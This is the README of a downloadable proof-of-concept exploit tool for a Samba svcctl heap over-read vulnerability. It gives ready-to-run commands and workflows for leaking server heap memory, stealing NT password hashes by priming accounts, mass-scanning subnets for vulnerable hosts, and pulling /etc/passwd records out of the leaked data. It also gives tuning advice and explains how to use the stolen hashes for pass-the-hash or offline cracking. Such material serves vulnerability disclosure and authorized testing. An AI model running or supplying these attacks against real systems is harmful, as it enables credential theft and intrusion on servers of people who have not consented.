# Sambav

**CVE-2026-125632: anonymous Samba svcctl QueryServiceStatusEx heap over-read — pure-Go PoC. Leak heap, steal NT hashes via NTLM auth priming, mass-scan CIDR/range targets. No impacket, no external deps.**

[![CI](https://github.com/ishanoshada/sambav/actions/workflows/ci.yml/badge.svg)](https://github.com/ishanoshada/sambav/actions/workflows/ci.yml)
[![Release](https://github.com/ishanoshada/sambav/actions/workflows/release.yml/badge.svg)](https://github.com/ishanoshada/sambav/actions/workflows/release.yml)
![Go](https://img.shields.io/badge/Go-1.22%2B-00ADD8?logo=go)

Sambav is a zero-dependency Go reimplementation of the CVE-2026-125632 proof of concept. It speaks SMB2, DCE/RPC, NTLMSSP/NTLMv2, SPNEGO and NDR/SCMR directly over TCP using only the Go standard library.

---

## Downloads

Latest release: [github.com/ishanoshada/sambav/releases/latest](https://github.com/ishanoshada/sambav/releases/latest)

| Platform | Architecture | Binary |
|---|---|---|
| Linux | x86_64 | [sambav-linux-amd64](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-linux-amd64) |
| Linux | ARM64 | [sambav-linux-arm64](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-linux-arm64) |
| Linux | ARMv7 | [sambav-linux-armv7](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-linux-armv7) |
| Linux | 32-bit x86 | [sambav-linux-386](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-linux-386) |
| Windows | 64-bit x86_64 | [sambav-windows-amd64.exe](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-windows-amd64.exe) |
| Windows | 32-bit x86 | [sambav-windows-386.exe](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-windows-386.exe) |
| macOS | Intel | [sambav-darwin-amd64](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-darwin-amd64) |
| macOS | Apple Silicon | [sambav-darwin-arm64](https://github.com/ishanoshada/sambav/releases/latest/download/sambav-darwin-arm64) |
| Checksums | SHA-256 | [checksums.txt](https://github.com/ishanoshada/sambav/releases/latest/download/checksums.txt) |

```bash
# Linux/macOS
chmod +x sambav-linux-amd64
./sambav-linux-amd64 --help

# Windows (PowerShell)
.\sambav-windows-amd64.exe --help
```

Verify release checksums:

```bash
sha256sum -c checksums.txt
```

---

## Quick start

```bash
# 1. Confirm the target leaks heap bytes
./sambav-linux-amd64 leak 10.0.0.10

# 2. Steal one account's NT hash without knowing it in advance
./sambav-linux-amd64 steal 10.0.0.10 --victim victim -n 40 --conns 5 --stop

# 3. Dump NT hashes from the rpcd_classic heap while priming accounts
./sambav-linux-amd64 dump 10.0.0.10 --prime user1,user2 -n 60 --conns 5

# 4. Mass-scan a list of targets and save vulnerable hosts to output.txt
./sambav-linux-amd64 scan targets.txt -c 50 -t 10 -o output.txt

# 5. Scan a subnet or IP range directly
./sambav-linux-amd64 scan 192.168.1.0/24 -c 50 -t 10 -o output.txt
./sambav-linux-amd64 scan 192.168.1.10-20 -o output.txt
```

Windows works the same way:

```powershell
.\sambav-windows-amd64.exe scan targets.txt -c 50 -t 10 -o output.txt
.\sambav-windows-amd64.exe scan 192.168.1.0/24 -o output.txt
```

> Sambav only needs outbound TCP/445 to the target. It can scan remote SMB servers from Windows, Linux or macOS without Docker. When testing against Docker containers, publish SMB on a host port, e.g. `-p 127.0.0.1:1445:445`, then scan `127.0.0.1:1445`.

---

## Build from source

Requires Go 1.22 or newer. There are no external Go modules.

```bash
git clone https://github.com/ishanoshada/sambav.git
cd sambav
go build -o sambav .
```

Or install with Go:

```bash
go install github.com/ishanoshada/sambav@latest
```

Cross-compile manually:

```bash
# Linux
GOOS=linux   GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-linux-amd64 .
GOOS=linux   GOARCH=arm64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-linux-arm64 .
GOOS=linux   GOARCH=arm GOARM=7 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-linux-armv7 .
GOOS=linux   GOARCH=386 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-linux-386 .

# Windows
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-windows-amd64.exe .
GOOS=windows GOARCH=386   CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-windows-386.exe .

# macOS
GOOS=darwin  GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-darwin-amd64 .
GOOS=darwin  GOARCH=arm64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o sambav-darwin-arm64 .
```

PowerShell equivalent:

```powershell
$env:GOOS='windows'; $env:GOARCH='amd64'; $env:CGO_ENABLED='0'
go build -trimpath -ldflags="-s -w" -o sambav-windows-amd64.exe .
Remove-Item Env:GOOS,Env:GOARCH,Env:CGO_ENABLED
```

---

## Modes

| Mode | Purpose |
|---|---|
| `leak` | Single/few oversized `RQueryServiceStatusEx` calls; reports leaked bytes and prints `VULNERABLE` / `NOT LEAKING`. |
| `steal` | Baselines existing heap hashes, primes one victim account via a failing NTLM bind, and detects newly leaked NT hash(es). |
| `dump` | Repeatedly primes accounts and leaks the `rpcd_classic` heap, collecting unique NT hashes with username attribution. |
| `scan` / `mass` / `check` | Concurrent mass vulnerability check of one or many targets; writes vulnerable targets to `output.txt`. |

### Common options

| Flag | Description |
|---|---|
| `-u, --user USER` | SMB user (default: anonymous) |
| `-p, --password PASS` | SMB password |
| `-d, --domain DOMAIN` | SMB domain |
| `-s, --service NAME` | `Spooler`, `NETLOGON`, `RemoteRegistry`, `WINS` (default: `Spooler`) |
| `--offered N` | Reply buffer size, 1–8192 (default: `8192`) |
| `-o, --out FILE` | Leak/dump/steal: raw leaked buffers. Scan: vulnerable target list |

### `leak`

```bash
./sambav leak 10.0.0.10
./sambav leak 10.0.0.10 -u user -p pass -n 5 -o leaked.bin
```

| Flag | Description |
|---|---|
| `-n, --iters N` | Number of leak calls (default: `1`) |

### `steal`

```bash
./sambav steal 10.0.0.10 --victim victim
./sambav steal 10.0.0.10 --victim victim --victim-domain CORP --conns 5 --stop
./sambav steal 10.0.0.10 --victim sambauser --expect a1b047aa52fe132946576edb159347a2 -n 40 --conns 5 --stop
```

| Flag | Description |
|---|---|
| `--victim NAME` | Account to prime and attribute (required) |
| `--victim-domain DOMAIN` | Domain for the victim NTLM bind |
| `-n, --iters N` | Priming rounds (default: `30`; use `40`–`80` if no hash appears) |
| `--conns N` | Parallel leak connections (default: `3`; `5`–`7` is faster for hash recovery) |
| `--baseline N` | Baseline leak rounds before priming (default: `2`) |
| `--expect HEX` | Lab self-check: exit 0 only if this 32-hex NT hash was stolen |
| `--stop` | Stop after the first new hash appears |

### `dump`

```bash
./sambav dump 10.0.0.10 --prime user1,user2 -n 60 --conns 5
./sambav dump 10.0.0.10 --prime-file users.txt -n 0 --conns 5
./sambav dump 10.0.0.10 --prime user1 -n 60 --conns 5 --offered 8192 -o heap.bin
```

| Flag | Description |
|---|---|
| `-n, --iters N` | Iterations (default: `50`; `0` runs until Ctrl-C; use `60`–`150` for reliable hash recovery) |
| `--conns N` | Leak connections (default: `3`; `5`–`7` reclaims more heap buffers per round) |
| `--prime a,b` | Comma-separated account names to force-load |
| `--prime-file FILE` | Read account names (one per line, extra columns ignored) to force-load |
| `-o, --out FILE` | Save every raw leaked buffer for offline inspection |

### `scan` / `mass`

```bash
./sambav scan targets.txt -c 50 -t 10 -o output.txt
./sambav scan 192.168.1.0/24 -c 100 -t 5 --details results.tsv --hashes-out hashes.tsv
./sambav scan -l - -q < targets.txt
./sambav scan targets.txt --resume --details results.tsv -o output.txt
```

| Flag | Description |
|---|---|
| `-l, --list FILE` | Target file (`-` reads stdin; defaults to `targets.txt` if present) |
| `-c, --concurrency N` | Parallel probes (default: `20`) |
| `-t, --timeout SEC` | Per-target timeout in seconds or Go duration, e.g. `5s` (default: `10`) |
| `--port PORT` | Default SMB port for targets without a port (default: `445`) |
| `--retries N` | Retry transient probe errors N times (default: `0`) |
| `--resume` | Skip targets already recorded in `--out` / `--details` and append |
| `--details FILE` | Write per-target TSV results |
| `--hashes-out FILE` | Write unique leaked NT hashes as TSV (`hash`, `user`, `target`) |
| `--limit N` | Cap the number of expanded targets |
| `-q, --quiet` | Only print vulnerable targets |
| `-o, --out FILE` | Vulnerable target list (default: `output.txt`) |

#### Target formats

- `host` or `host:port`
- IPv4 CIDR, e.g. `192.168.1.0/24` (network/broadcast skipped; limit 65,536 hosts per range)
- IPv4 range, e.g. `192.168.1.10-20` or `192.168.1.10-192.168.1.50`
- `smb://host:port`
- Comma-separated targets, multiple positional targets, or one per line in a file
- Blank lines and `#` comments are ignored; duplicates are removed

See [`examples/targets.txt`](examples/targets.txt).

#### Scan output

- `-o output.txt` — one vulnerable target per line (clean, pipeline-friendly)
- `--details results.tsv` — TSV columns:
  `target`, `status`, `returned`, `needed`, `errcode`, `nonzero`, `hashes`, `duration_ms`, `error`
- `--hashes-out hashes.tsv` — TSV columns: `hash`, `user`, `target` (opportunistic; may be empty because scan does not prime accounts — use `steal`/`dump` for reliable hash extraction)

#### Exit codes

| Mode | Exit `0` | Exit `1` |
|---|---|---|
| `leak` | Non-zero heap bytes leaked | Patched / all-zero tail |
| `steal` | At least one hash stolen (and `--expect` matched if given) | No new hash / mismatch |
| `dump` | At least one unique NT hash seen | No hashes seen |
| `scan` | At least one vulnerable target | No vulnerable targets / probe errors only |

Usage errors exit with code `2`.

#### Reading scan outputs

Sample console output:

```text
[*] scanning 4 target(s): concurrency=4 timeout=5s service=Spooler offered=8192
[*] vulnerable targets -> output.txt
[1/4] [!] ERROR 127.0.0.1:1  dial tcp 127.0.0.1:1: connect: connection refused
[2/4] [+] VULN  samba-vuln  nz=1794 returned=8192
[3/4] [+] VULN  samba-debug  nz=1795 returned=8192
[4/4] [!] ERROR nonexistent.invalid  dial tcp: lookup nonexistent.invalid: no such host

=== scan summary ===
  targets=4 scanned=4 vulnerable=2 safe=0 errors=2 unique_hashes=0 elapsed=685ms
  vulnerable list: output.txt
```

- `status` in `--details`: `VULN` (leaked non-zero heap bytes), `SAFE` (SMB/RPC worked but tail was zeroed / patched), or `ERROR` (connection/auth/timeout failure).
- `output.txt` (vulnerable targets only, one per line):

```text
samba-debug
samba-vuln
```

- `details.tsv`:

```text
target	status	returned	needed	errcode	nonzero	hashes	duration_ms	error
samba-debug	VULN	8192	8192	0x00000000	1794		578	
samba-vuln	VULN	8192	8192	0x00000000	1795		679	
```

- `hashes.tsv` (`--hashes-out`, one line per unique hash; may be empty on a quiet host because scan is unprimed):

```text
a1b047aa52fe132946576edb159347a2	sambauser	samba-debug
```

Use `-q` to hide `safe`/`ERROR` lines (startup headers and the summary are still printed); use `--resume` to skip targets already present in `output.txt`/`details.tsv` and continue a large scan.

---

## How to get the correct hash (step-by-step)

Sambav recovers NT hashes (NTOWF) from the `rpcd_classic` heap. Heap reuse is not fully deterministic, so follow this workflow for reliable results.

### 1. Confirm the target is vulnerable

```bash
./sambav leak 10.0.0.10
```

Expected on a vulnerable host (real lab output):

```text
[0] service=Spooler returned=8192 needed=8192 err=0x00000000 nonzero_after_struct=1794
    SERVICE_STATUS_PROCESS : 100100000100000001000000000000000000000000000000000000001d02000000000000
    heap tail (first 96B)  : 0000000502000000010200000000001601000000feff0000010200000000001602000000feff0000...

VULNERABLE - 1794 non-zero bytes leaked past the 36-byte structure
```

and exit code `0`. `nonzero_after_struct` must be greater than `0`; the exact count varies per host and run.

If you get `SMB status 0xc0000022` (access denied), pass valid SMB credentials for opening `\svcctl`:

```bash
./sambav leak 10.0.0.10 -u user -p 'password' -d DOMAIN
```

The SMB session only needs to open the pipe; leaked hashes come from the heap of the Samba RPC worker serving that connection.

### 2. Dump hashes for known account names (recommended)

Prime the accounts you want Samba to load into the worker heap:

```bash
# One or more accounts (recommended starting point)
./sambav dump 10.0.0.10 --prime user1,user2 -n 60 --conns 5

# Or read names from a file (one account per line, extra columns ignored)
./sambav dump 10.0.0.10 --prime-file users.txt -n 60 --conns 5
```

What the flags mean in practice:

- `--prime user1,user2`: performs a failing NTLM bind as each named account. Samba still looks up the account in `passdb.tdb`, copying its record — including the 16-byte NT hash — into the `rpcd_classic` heap.
- `--conns 5` instead of the default `3`: more leak connections reclaim more heap buffers per round, so hashes usually appear much faster. Try `--conns 7` if needed.
- `-n 60` or higher: each round also opens a fresh churn connection and primes on its association group, so recently freed chunks containing account records are reused. If nothing appears, raise `-n` (e.g. `-n 120`) or run `-n 0` and stop with Ctrl-C.
- Keep `--offered 8192` (default); smaller values leak fewer bytes.

Real output from the lab:

```text
dumping heap of rpcd_classic via svcctl (5 conns, assoc groups ['0xe57e', '0x112d5', '0x2d6be', '0x32a47', '0x4bd9a']); priming sambauser
[iter 2 conn 0] NT hash: a1b047aa52fe132946576edb159347a2  user=sambauser

=== 1 unique NT hash(es) seen in the heap ===
  sambauser        a1b047aa52fe132946576edb159347a2
```

Lines labelled `[iter N conn C]` come from the persistent leak connections; `[iter N churn]` comes from the fresh connection opened each round. Both are normal.

If a hash is reported as `user=?`, the NT hash is still valid — only the nearby-username heuristic could not identify the name. Include that account in `--prime`/`--prime-file`, or confirm it with `steal --victim <name> --expect <hash>`.

Save raw leaked buffers for offline inspection with `-o`:

```bash
./sambav dump 10.0.0.10 --prime-file users.txt -n 60 --conns 5 -o heap.bin
```

### 3. Steal and verify a single account

```bash
./sambav steal 10.0.0.10 --victim sambauser -n 40 --conns 5 --stop
```

To verify a known hash (for example from a lab password or `pdbedit -L -w`), add `--expect`:

```bash
./sambav steal 10.0.0.10 --victim sambauser \
  --expect a1b047aa52fe132946576edb159347a2 \
  -n 40 --conns 5 --stop
```

Expected success output:

```text
[iter 24 conn 0] NEW NT hash (attributed to sambauser): a1b047aa52fe132946576edb159347a2

stolen NT hash(es) for sambauser: a1b047aa52fe132946576edb159347a2
lab self-check: expected a1b047aa52fe132946576edb159347a2 -> MATCH
```

`steal` records a baseline first, primes only the victim, and reports hashes that were not in the baseline. If it reports `no new NT hash appeared`:

- Increase `-n` and `--conns` (e.g. `-n 80 --conns 5` or `-n 150 --conns 7`).
- Try again after a short pause. If the worker heap already contains a hash from an earlier session, it may be captured in the baseline and not reported as "new"; `dump --prime <victim>` will still display it with username attribution.
- If the account's password was recently changed (e.g. lab `smbpasswd`), make sure Samba is using the updated `passdb` record before expecting the new hash. Some test containers reset their passdb on restart, so reapply `smbpasswd` after starting the container.

### 4. Confirm the hash is correct

- An NT hash is **16 bytes = 32 hex characters**, no `0x`, no spaces. Example: `a1b047aa52fe132946576edb159347a2` = `MD4(UTF-16LE("ishan123"))`.
- The extractor finds records containing marker `01 02 00 00 00 00 00 00 10 00 00 00` followed by those 16 bytes, and skips all-zero hashes.
- Use `steal --victim <name> --expect <32-hex>` for an automated check: exit code `0` plus `lab self-check ... -> MATCH` confirms the hash was leaked.
- For lab verification on a Samba host, compare with the NT hash column from:

```bash
pdbedit -L -w
# e.g. sambauser:1000:...:A1B047AA52FE132946576EDB159347A2:[UX...]
```

- The leaked value is the NT hash/NTOWF, not the plaintext password. It can be used for pass-the-hash where accepted or for offline cracking.

### 5. Quick troubleshooting

| Symptom | Fix |
|---|---|
| `0xc0000022` / access denied | Supply valid SMB creds with `-u`, `-p`, `-d` |
| `NOT LEAKING` / all-zero tail | Target is patched or different service; try `-s NETLOGON` / `RemoteRegistry` / `WINS` |
| `0 unique NT hash(es)` in `dump` | Add `--prime` / `--prime-file`; raise `--conns` to 5–7 and `-n` to 60–150 |
| `no new NT hash` in `steal` | Raise `-n` / `--conns`; hash may already be in baseline — use `dump --prime` |
| Hash shown with `user=?` | Attribution heuristic missed the name; use `steal --victim NAME --expect HASH` or prime that account |
| Old hash still leaks after changing a password | The worker heap may still hold a stale passdb copy; restart Samba/`rpcd_classic` (or retry) and confirm the current hash with `pdbedit -L -w` |
| `scan --hashes-out` is empty | Normal on a quiet host — `scan` is unprimed; use `steal`/`dump` for hash extraction |
| Target unreachable from Windows | Publish Docker SMB port (`-p 127.0.0.1:1445:445`) and scan `127.0.0.1:1445` |

### 6. Leak other heap-resident fragments (`/etc/passwd`, usernames, paths)

The svcctl bug is an over-read of `rpcd_classic`'s heap, so it does not only expose passdb records. Anything already resident in that same worker's heap can appear in leaked buffers - for example `/etc/passwd` entries loaded by NSS during account lookups, usernames, home directories, shell paths, SIDs, service/registry strings, and TDB paths.

`dump`, `steal`, and `leak` only print extracted NT hashes automatically. To see the raw data, save the leaked buffers with `-o FILE` (the file contains every 8192-byte reply concatenated):

```bash
./sambav dump 10.0.0.10 --prime sambauser,otheruser -n 60 --conns 5 -o leak.bin
```

Then scan `leak.bin` for passwd-style records. This lab-verified extractor uses only the Python standard library:

```bash
python3 - leak.bin <<'EOF'
import re, sys

data = open(sys.argv[1], "rb").read()
shells = {"sh", "bash", "dash", "zsh", "ash", "false", "nologin", "halt", "sync"}
seen = []
for m in re.finditer(rb"[ -~]{8,}", data):
    s = m.group().decode("ascii")
    p = s.split(":")
    if (len(p) == 7 and p[0][:1].isalpha()
            and all(c.isalnum() or c in "_-" for c in p[0])
            and p[2].isdigit() and p[3].isdigit()
            and p[5].startswith("/") and p[6].startswith("/")
            and p[6].rsplit("/", 1)[-1] in shells):
        if s not in seen:
            seen.append(s)
print(*seen, sep="\n")
EOF
```

Real output from the lab (`samba-vuln`, 60 rounds, 5 connections):

```text
sambauser:x:1000:1000::/invalid:/bin/false
otheruser:x:1001:1001::/invalid:/bin/false
goverify:x:1002:1002::/home/goverify:/bin/false
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/usr/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/usr/sbin/nologin
...
```

This happens because Samba resolves accounts through NSS (`getpwnam`/`getpwuid`) while authenticating in `rpcd_classic`; the local user database read from `/etc/passwd` stays in freed heap buffers, which the oversized `RQueryServiceStatusEx` reply then returns.

Tips for recovering more fragments:

- Prime known accounts (`--prime sambauser,otheruser` or `--prime-file users.txt`) and use `--conns 5` with `-n 60` or more (or `-n 0` until Ctrl-C). More fresh connections reclaim more heap chunks.
- Keep `--offered 8192` (default); a larger reply exposes more heap bytes per call.
- Records may be truncated, split across allocations, or interleaved with binary data. The extractor above filters to clean, complete entries; repeated runs or higher `-n` can recover more.
- Entries for accounts you did not prime can still appear because NSS loads `/etc/passwd` as a whole (for example `halt`, `mail`, `ftp`, `nobody`, `systemd-oom`, `unbound`).

Limitations:

- This is residual-memory disclosure, not arbitrary file read. Only data that `rpcd_classic` already had in its heap (for example files read by NSS, passdb records, TDB/registry strings) can leak; files never loaded by that process will not appear.
- `/etc/passwd` leaks because NSS reads it during user lookups; it does not mean `/etc/shadow` or arbitrary paths can be requested. Treat recovered entries as partial fragments, not a guaranteed full copy.
- For files on SMB shares, a leaked NT hash can be used for SMB pass-the-hash as the victim account (if that account has read access to the share). 

---

## How it works

CVE-2026-125632 is an anonymous heap over-read in Samba's `svcctl` RPC service.

- **Handler:** `_svcctl_QueryServiceStatusEx()` in `source3/rpc_server/svcctl/srv_svcctl_nt.c`
- **Interface:** SCMR `367ABB81-9844-35F1-AD32-98F038001003` v2.0 over `\svcctl`
- **Opnum:** 40 (`RQueryServiceStatusEx`)
- **Affected:** all Samba roles since 3.4.0
- **Fixed in:** Samba 4.25.4 / 4.24.11 / 4.23.15

The client requests `InfoLevel = SERVICE_STATUS_PROCESS` with an attacker-chosen `cbBufSize` up to 8192 bytes. The server handler writes only the 36-byte `SERVICE_STATUS_PROCESS` structure but returns `needed = cbBufSize` bytes. The remaining bytes are stale heap contents from the multi-client, long-lived `rpcd_classic` worker.

### Leak confirmation

`leak` checks whether any byte after the 36-byte structure is non-zero. On a patched server the tail is zeroed.

### Priming and NT hash theft

1. Samba loads the target account's passdb record — including its 16-byte NT hash/NTOWF — into `rpcd_classic`'s heap when verifying an NTLM authentication.
2. `prime` performs a failing NTLM bind as the victim (wrong password) so the account lookup still happens.
3. `samba-dcerpcd` routes RPC associations to a specific worker; Sambav captures the leak connection's `assoc_group` from `bind_ack` and pins the priming bind to the same association group.
4. A leaked heap copy contains the account record with marker:
   `01 02 00 00 00 00 00 00 10 00 00 00` followed by the 16-byte NT hash.
5. `steal` attributes hashes that appear after priming and were not in the baseline. `dump` cycles through account names and reports unique hashes with a username heuristic based on nearby heap strings.
6. Both `steal` and `dump` also open a fresh leak connection each round (logs show `churn`), prime on that new association group, and leak again. A fixed connection tends to reuse its existing 8 KB talloc buffer; the fresh connection reclaims recently freed heap chunks that contain the just-loaded account record, which is why extra rounds and `--conns 5`+ make hash recovery reliable.

### Scanning

`scan` opens an anonymous SMB2 session, binds SCMR, opens `\svcctl`, opens the configured service and issues `RQueryServiceStatusEx` with `--offered` bytes. Targets returning non-zero bytes after the 36-byte structure are marked `VULN` and saved to the output list. Any NT hashes already present in leaked buffers are optionally recorded to `--hashes-out`.

---

## Repository layout

```text
.
├── .github/workflows/
│   ├── ci.yml              # go vet, go test, cross-build smoke tests
│   └── release.yml         # cross-build binaries, checksums, GitHub Release
├── examples/
│   └── targets.txt         # sample scan target formats
├── .gitignore
├── README.md
├── go.mod                  # module github.com/ishanoshada/sambav (stdlib only)
├── main.go                 # CLI, modes, leak/steal/dump
├── scan.go                 # mass scan, target parsing, TSV outputs
├── smb2.go                 # SMB2 client, session setup, pipe I/O, signing
├── rpc.go                  # DCE/RPC bind/auth, SCMR calls, priming
├── ntlm.go                 # NTLMSSP, NTLMv2, signing helpers
├── spnego.go               # SPNEGO DER encode/parse
└── md4.go                  # MD4 and NTLM hash helpers
```

The project is a single `package main` at the repository root; `go build .` produces the binary.

---

## Releases and CI

- **CI** (`.github/workflows/ci.yml`) runs `go vet`, `go test` and cross-builds on pushes and pull requests.
- **Release** (`.github/workflows/release.yml`) runs on tags `v*` or manual `workflow_dispatch`.

Publish a release:

```bash
git tag v1.0.0
git push origin v1.0.0
```

The workflow will:

1. Cross-compile Linux amd64/arm64/armv7/386, Windows amd64/386 and macOS amd64/arm64 binaries with `CGO_ENABLED=0`.
2. Upload them as workflow artifacts.
3. Generate `checksums.txt` (SHA-256).
4. Create a GitHub Release with download links for every binary and `checksums.txt`.

You can also trigger **Release** manually from the Actions tab and provide a tag such as `v1.0.0`; leave the tag empty to only build and upload workflow artifacts.

---

## Legal / authorized use

Sambav is a security research proof of concept for CVE-2026-125632. Use it only against systems you own or have explicit written authorization to test. Unauthorized scanning, credential theft or access to computer systems is illegal.
